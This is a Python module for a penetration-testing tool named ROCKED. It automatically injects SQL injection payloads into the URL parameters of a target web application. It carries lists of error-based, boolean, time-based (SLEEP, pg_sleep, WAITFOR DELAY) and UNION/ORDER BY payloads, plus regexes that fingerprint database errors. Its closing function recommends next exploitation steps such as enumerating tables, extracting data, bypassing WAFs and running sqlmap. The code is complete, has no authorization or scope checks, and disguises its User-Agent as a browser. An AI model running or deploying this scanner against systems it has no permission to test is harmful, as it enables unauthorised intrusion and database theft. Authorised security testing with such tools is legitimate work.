"""
SQL Injection Detection Module for ROCKED
Identifies potential SQL injection vulnerabilities in web applications.
"""

import requests
import re
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from typing import Dict, Callable, List, Tuple
import concurrent.futures


class SQLiDetector:
    """Detects potential SQL injection vulnerabilities."""

    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.timeout = 10
        self.time_threshold = 5  # seconds for time-based detection

        # Error patterns indicating SQL injection by database type
        self.error_patterns = {
            'MySQL': [
                r"SQL syntax.*MySQL",
                r"Warning.*mysql_",
                r"MySqlException",
                r"valid MySQL result",
                r"check the manual that corresponds to your (MySQL|MariaDB)",
                r"MySqlClient\.",
                r"com\.mysql\.jdbc",
                r"Unclosed quotation mark after the character string",
                r"org\.hibernate\.QueryException"
            ],
            'PostgreSQL': [
                r"PostgreSQL.*ERROR",
                r"Warning.*\Wpg_",
                r"valid PostgreSQL result",
                r"Npgsql\.",
                r"PG::SyntaxError:",
                r"org\.postgresql\.util\.PSQLException",
                r"ERROR:\s+syntax error at or near"
            ],
            'MSSQL': [
                r"Driver.*SQL[\-\_\ ]*Server",
                r"OLE DB.*SQL Server",
                r"\bSQL Server[^&lt;&quot;]+Driver",
                r"Warning.*mssql_",
                r"\bSQL Server[^&lt;&quot;]+[0-9a-fA-F]{8}",
                r"System\.Data\.SqlClient\.SqlException",
                r"(?s)Exception.*\WRoadhouse\.Cms\.",
                r"Unclosed quotation mark after the character string",
                r"Microsoft OLE DB Provider for ODBC Drivers"
            ],
            'Oracle': [
                r"\bORA-[0-9][0-9][0-9][0-9]",
                r"Oracle error",
                r"Oracle.*Driver",
                r"Warning.*\Woci_",
                r"Warning.*\Wora_",
                r"oracle\.jdbc\.driver",
                r"quoted string not properly terminated",
                r"SQL command not properly ended"
            ],
            'SQLite': [
                r"SQLite/JDBCDriver",
                r"SQLite\.Exception",
                r"System\.Data\.SQLite\.SQLiteException",
                r"Warning.*sqlite_",
                r"Warning.*SQLite3::",
                r"\[SQLITE_ERROR\]",
                r"SQLITE_CONSTRAINT"
            ],
            'Generic': [
                r"SQL syntax",
                r"syntax error",
                r"mysql_fetch",
                r"num_rows",
                r"unexpected end of SQL",
                r"Warning: pg_",
                r"SQLSyntaxErrorException",
                r"quoted string not properly terminated"
            ]
        }

        # Payloads for different detection methods
        self.error_payloads = [
            "'",
            "\"",
            "'--",
            "\"--",
            "' OR '1",
            "\" OR \"1",
            "';--",
            "\";--",
            "1'",
            "1\"",
            "\\",
            "'\"",
            "''",
            "\"\"",
            "`",
            "' AND '1'='1",
            "' AND '1'='2",
            "') OR ('1'='1",
            "' OR 'x'='x",
            "admin'--",
            "1 OR 1=1",
            "1' OR '1'='1",
            "1\" OR \"1\"=\"1",
            "' OR ''='",
            "' OR 1=1--",
            "\" OR 1=1--",
            "or 1=1--",
            "' or 1=1/*",
            "') or ('1'='1--",
        ]

        self.boolean_payloads = [
            ("' AND '1'='1", "' AND '1'='2"),
            ("' AND 1=1--", "' AND 1=2--"),
            ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
            (" AND 1=1", " AND 1=2"),
            (" AND 1=1--", " AND 1=2--"),
            ("') AND ('1'='1", "') AND ('1'='2"),
            ("' AND 1=1#", "' AND 1=2#"),
            (" OR 1=1", " OR 1=2"),
        ]

        self.time_payloads = {
            'MySQL': [
                "' AND SLEEP(5)--",
                "\" AND SLEEP(5)--",
                "' AND SLEEP(5)#",
                "'; WAITFOR DELAY '0:0:5'--",
                "1' AND SLEEP(5)--",
                "') AND SLEEP(5)--",
                "' OR SLEEP(5)--",
                "1; WAITFOR DELAY '0:0:5'--",
                "'; SELECT SLEEP(5)--"
            ],
            'PostgreSQL': [
                "'; SELECT pg_sleep(5)--",
                "' AND pg_sleep(5)--",
                "\" AND pg_sleep(5)--",
                "'; SELECT pg_sleep(5);--",
                "1; SELECT pg_sleep(5)--"
            ],
            'MSSQL': [
                "'; WAITFOR DELAY '0:0:5'--",
                "\"; WAITFOR DELAY '0:0:5'--",
                "1; WAITFOR DELAY '0:0:5'--",
                "'); WAITFOR DELAY '0:0:5'--",
                "'; WAITFOR DELAY '00:00:05'--"
            ],
            'Oracle': [
                "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
                "1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
                "' || DBMS_PIPE.RECEIVE_MESSAGE('a',5)--"
            ],
            'SQLite': [
                "' AND (SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2)))))--",
                "\" AND (SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2)))))--"
            ]
        }

        self.union_payloads = [
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
            "\" UNION SELECT NULL--",
            " UNION SELECT NULL--",
            "') UNION SELECT NULL--",
            "' UNION ALL SELECT NULL--",
            "' UNION SELECT 1--",
            "' UNION SELECT 1,2--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT 1,2,3,4--",
            "' UNION SELECT 1,2,3,4,5--",
        ]

    def detect(self, url: str, methods: Dict[str, bool], db_hint: str,
               log_callback: Callable[[str, str], None]) -> Dict:
        """
        Run SQL injection detection on the target URL.

        Args:
            url: Target URL with parameters
            methods: Dictionary of detection methods to use
            db_hint: Database type hint or 'Auto-detect'
            log_callback: Function to log messages (msg, tag)

        Returns:
            Dictionary of findings
        """
        results = {
            'vulnerable': False,
            'injection_points': [],
            'database_type': None,
            'recommendations': []
        }

        log_callback(f"[*] Analyzing URL structure...", 'info')

        # Parse URL and identify injection points
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if not params:
            log_callback("[!] No URL parameters found to test", 'warning')
            log_callback("[*] Tip: Make sure URL has parameters like ?id=1&name=test", 'info')

            # Check if it's a POST form URL - suggest checking forms
            log_callback("\n[*] Checking for common parameter patterns...", 'info')
            common_params = ['id', 'page', 'user', 'name', 'search', 'query', 'cat', 'category',
                           'item', 'product', 'article', 'post', 'view', 'file', 'action']

            log_callback(f"[+] Try appending these common parameters:", 'info')
            for param in common_params[:5]:
                log_callback(f"    {url}?{param}=1", 'info')
            return results

        log_callback(f"[+] Found {len(params)} parameter(s): {', '.join(params.keys())}", 'success')

        # Get baseline response
        log_callback("\n[*] Getting baseline response...", 'info')
        try:
            baseline = self.session.get(url, timeout=self.timeout)
            baseline_length = len(baseline.text)
            baseline_status = baseline.status_code
            log_callback(f"[+] Baseline: Status {baseline_status}, Length: {baseline_length}", 'success')
        except Exception as e:
            log_callback(f"[!] Failed to get baseline: {str(e)}", 'error')
            return results

        # Test each parameter
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ''
            log_callback(f"\n{'='*50}", 'header')
            log_callback(f"[*] Testing parameter: {param_name} (value: {original_value})", 'header')
            log_callback(f"{'='*50}", 'header')

            # Error-based detection
            if methods.get('error'):
                log_callback("\n[*] Running Error-based Detection...", 'info')
                error_result = self._test_error_based(url, param_name, original_value,
                                                      db_hint, log_callback)
                if error_result['vulnerable']:
                    results['vulnerable'] = True
                    results['injection_points'].append({
                        'parameter': param_name,
                        'type': 'error-based',
                        'database': error_result.get('database'),
                        'payload': error_result.get('payload')
                    })
                    if error_result.get('database'):
                        results['database_type'] = error_result['database']

            # Boolean-based detection
            if methods.get('boolean'):
                log_callback("\n[*] Running Boolean-based Detection...", 'info')
                bool_result = self._test_boolean_based(url, param_name, original_value,
                                                       baseline_length, log_callback)
                if bool_result['vulnerable']:
                    results['vulnerable'] = True
                    results['injection_points'].append({
                        'parameter': param_name,
                        'type': 'boolean-based',
                        'payload': bool_result.get('payload')
                    })

            # Time-based detection
            if methods.get('time'):
                log_callback("\n[*] Running Time-based Detection (this may take a while)...", 'info')
                time_result = self._test_time_based(url, param_name, original_value,
                                                    db_hint, log_callback)
                if time_result['vulnerable']:
                    results['vulnerable'] = True
                    results['injection_points'].append({
                        'parameter': param_name,
                        'type': 'time-based',
                        'database': time_result.get('database'),
                        'payload': time_result.get('payload')
                    })
                    if time_result.get('database'):
                        results['database_type'] = time_result['database']

            # UNION-based detection
            if methods.get('union'):
                log_callback("\n[*] Running UNION-based Detection...", 'info')
                union_result = self._test_union_based(url, param_name, original_value,
                                                      log_callback)
                if union_result['vulnerable']:
                    results['vulnerable'] = True
                    results['injection_points'].append({
                        'parameter': param_name,
                        'type': 'union-based',
                        'columns': union_result.get('columns'),
                        'payload': union_result.get('payload')
                    })

        # Generate summary and recommendations
        log_callback(f"\n{'='*60}", 'header')
        log_callback("[*] DETECTION SUMMARY", 'header')
        log_callback(f"{'='*60}", 'header')

        if results['vulnerable']:
            log_callback("\n[!] POTENTIAL SQL INJECTION DETECTED!", 'error')
            log_callback(f"[+] Vulnerable parameters: {len(results['injection_points'])}", 'warning')

            for point in results['injection_points']:
                log_callback(f"\n  Parameter: {point['parameter']}", 'warning')
                log_callback(f"  Type: {point['type']}", 'info')
                if point.get('database'):
                    log_callback(f"  Database: {point['database']}", 'info')
                if point.get('columns'):
                    log_callback(f"  Columns: {point['columns']}", 'info')
                log_callback(f"  Payload: {point.get('payload', 'N/A')}", 'info')

            # Recommendations
            log_callback("\n[*] RECOMMENDED NEXT STEPS:", 'header')
            self._generate_recommendations(results, log_callback)

        else:
            log_callback("\n[+] No SQL injection vulnerabilities detected with current tests", 'success')
            log_callback("[*] This doesn't guarantee the target is secure", 'info')
            log_callback("[*] Consider:", 'info')
            log_callback("    - Testing POST parameters", 'info')
            log_callback("    - Testing cookies and headers", 'info')
            log_callback("    - Using different encoding (URL, double URL, etc.)", 'info')
            log_callback("    - Testing with authentication", 'info')

        return results

    def _inject_payload(self, url: str, param_name: str, payload: str) -> Tuple[str, requests.Response]:
        """Inject payload into URL parameter and return modified URL and response."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        # Inject payload
        params[param_name] = [payload]

        # Rebuild URL
        new_query = urlencode(params, doseq=True)
        new_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                             parsed.params, new_query, parsed.fragment))

        response = self.session.get(new_url, timeout=self.timeout)
        return new_url, response

    def _test_error_based(self, url: str, param_name: str, original_value: str,
                          db_hint: str, log_callback: Callable) -> Dict:
        """Test for error-based SQL injection."""
        result = {'vulnerable': False}

        for payload in self.error_payloads:
            try:
                test_value = original_value + payload
                test_url, response = self._inject_payload(url, param_name, test_value)

                # Check for database errors
                db_detected = self._detect_database_error(response.text, db_hint)
                if db_detected:
                    log_callback(f"[!] Error detected with payload: {payload}", 'warning')
                    log_callback(f"    Database signature: {db_detected}", 'warning')
                    result['vulnerable'] = True
                    result['database'] = db_detected
                    result['payload'] = payload
                    return result

            except Exception as e:
                continue

        log_callback("[+] No error-based injection detected", 'success')
        return result

    def _test_boolean_based(self, url: str, param_name: str, original_value: str,
                            baseline_length: int, log_callback: Callable) -> Dict:
        """Test for boolean-based SQL injection."""
        result = {'vulnerable': False}
        threshold = 0.1  # 10% difference threshold

        for true_payload, false_payload in self.boolean_payloads:
            try:
                # Test TRUE condition
                true_value = original_value + true_payload
                _, true_response = self._inject_payload(url, param_name, true_value)
                true_length = len(true_response.text)

                # Test FALSE condition
                false_value = original_value + false_payload
                _, false_response = self._inject_payload(url, param_name, false_value)
                false_length = len(false_response.text)

                # Compare responses
                if true_length != false_length:
                    diff_ratio = abs(true_length - false_length) / max(true_length, false_length, 1)
                    if diff_ratio > threshold:
                        log_callback(f"[!] Boolean-based difference detected!", 'warning')
                        log_callback(f"    TRUE payload length: {true_length}", 'info')
                        log_callback(f"    FALSE payload length: {false_length}", 'info')
                        log_callback(f"    Difference: {diff_ratio*100:.1f}%", 'info')
                        result['vulnerable'] = True
                        result['payload'] = f"TRUE: {true_payload} / FALSE: {false_payload}"
                        return result

            except Exception as e:
                continue

        log_callback("[+] No boolean-based injection detected", 'success')
        return result

    def _test_time_based(self, url: str, param_name: str, original_value: str,
                         db_hint: str, log_callback: Callable) -> Dict:
        """Test for time-based SQL injection."""
        result = {'vulnerable': False}

        # Determine which payloads to test
        if db_hint and db_hint != 'Auto-detect':
            databases = [db_hint]
        else:
            databases = ['MySQL', 'MSSQL', 'PostgreSQL', 'Oracle']

        for db in databases:
            if db not in self.time_payloads:
                continue

            log_callback(f"[*] Testing {db} time-based payloads...", 'info')

            for payload in self.time_payloads[db][:3]:  # Limit to first 3 per DB
                try:
                    test_value = original_value + payload

                    start_time = time.time()
                    _, response = self._inject_payload(url, param_name, test_value)
                    elapsed = time.time() - start_time

                    if elapsed >= self.time_threshold:
                        log_callback(f"[!] Time-based delay detected!", 'warning')
                        log_callback(f"    Payload: {payload}", 'info')
                        log_callback(f"    Response time: {elapsed:.2f}s (threshold: {self.time_threshold}s)", 'info')
                        result['vulnerable'] = True
                        result['database'] = db
                        result['payload'] = payload
                        return result

                except requests.Timeout:
                    # Timeout might indicate successful time-based injection
                    log_callback(f"[!] Request timeout - possible time-based injection!", 'warning')
                    log_callback(f"    Payload: {payload}", 'info')
                    result['vulnerable'] = True
                    result['database'] = db
                    result['payload'] = payload
                    return result
                except Exception as e:
                    continue

        log_callback("[+] No time-based injection detected", 'success')
        return result

    def _test_union_based(self, url: str, param_name: str, original_value: str,
                          log_callback: Callable) -> Dict:
        """Test for UNION-based SQL injection and determine column count."""
        result = {'vulnerable': False}

        # First, try to find the number of columns using ORDER BY
        log_callback("[*] Attempting to determine column count...", 'info')
        columns = self._find_column_count(url, param_name, original_value, log_callback)

        if columns:
            log_callback(f"[!] Found {columns} columns using ORDER BY", 'warning')
            result['vulnerable'] = True
            result['columns'] = columns
            result['payload'] = f"' ORDER BY {columns}--"
            return result

        # Try UNION SELECT NULL approach
        for payload in self.union_payloads:
            try:
                test_value = original_value + payload
                _, response = self._inject_payload(url, param_name, test_value)

                # Check if UNION was successful (no error, different response)
                if response.status_code == 200:
                    # Look for signs of successful UNION
                    if 'null' in response.text.lower() or 'NULL' in response.text:
                        null_count = payload.count('NULL') or payload.count('null')
                        log_callback(f"[!] UNION-based injection possible!", 'warning')
                        log_callback(f"    Payload: {payload}", 'info')
                        result['vulnerable'] = True
                        result['columns'] = null_count if null_count else 'unknown'
                        result['payload'] = payload
                        return result

            except Exception as e:
                continue

        log_callback("[+] No UNION-based injection detected", 'success')
        return result

    def _find_column_count(self, url: str, param_name: str, original_value: str,
                           log_callback: Callable) -> int:
        """Attempt to find column count using ORDER BY."""
        for i in range(1, 21):  # Test up to 20 columns
            try:
                payload = f"' ORDER BY {i}--"
                test_value = original_value + payload
                _, response = self._inject_payload(url, param_name, test_value)

                # If we get an error, previous number was the max
                if response.status_code != 200 or self._detect_database_error(response.text, 'Auto-detect'):
                    if i > 1:
                        return i - 1
                    break

            except Exception:
                if i > 1:
                    return i - 1
                break

        return None

    def _detect_database_error(self, response_text: str, db_hint: str) -> str:
        """Detect database type from error messages."""
        # If specific DB hint, check that first
        if db_hint and db_hint != 'Auto-detect':
            for pattern in self.error_patterns.get(db_hint, []):
                if re.search(pattern, response_text, re.IGNORECASE):
                    return db_hint

        # Check all database patterns
        for db_type, patterns in self.error_patterns.items():
            for pattern in patterns:
                if re.search(pattern, response_text, re.IGNORECASE):
                    return db_type

        return None

    def _generate_recommendations(self, results: Dict, log_callback: Callable):
        """Generate next step recommendations based on findings."""
        db_type = results.get('database_type', 'Unknown')
        injection_types = [p['type'] for p in results['injection_points']]

        log_callback("", 'info')

        if 'error-based' in injection_types:
            log_callback("1. ERROR-BASED EXPLOITATION:", 'warning')
            log_callback("   - Extract database version", 'info')
            log_callback("   - Enumerate database names", 'info')
            log_callback("   - Extract table names", 'info')

            if db_type == 'MySQL':
                log_callback("   Example: ' UNION SELECT @@version--", 'info')
            elif db_type == 'MSSQL':
                log_callback("   Example: ' UNION SELECT @@version--", 'info')
            elif db_type == 'PostgreSQL':
                log_callback("   Example: ' UNION SELECT version()--", 'info')

        if 'union-based' in injection_types:
            log_callback("\n2. UNION-BASED EXPLOITATION:", 'warning')
            log_callback("   - Identify injectable columns", 'info')
            log_callback("   - Extract data through UNION", 'info')

        if 'time-based' in injection_types:
            log_callback("\n3. TIME-BASED EXPLOITATION:", 'warning')
            log_callback("   - Use conditional time delays", 'info')
            log_callback("   - Extract data character by character", 'info')
            log_callback("   - Consider using sqlmap for automation", 'info')

        if 'boolean-based' in injection_types:
            log_callback("\n4. BOOLEAN-BASED EXPLOITATION:", 'warning')
            log_callback("   - Use true/false conditions", 'info')
            log_callback("   - Extract data bit by bit", 'info')

        log_callback("\n5. GENERAL RECOMMENDATIONS:", 'header')
        log_callback("   - Run sqlmap for comprehensive testing", 'info')
        log_callback("   - Check for WAF/IDS bypasses if filtered", 'info')
        log_callback("   - Test other injection points (POST, cookies)", 'info')
        log_callback("   - Document all findings for report", 'info')
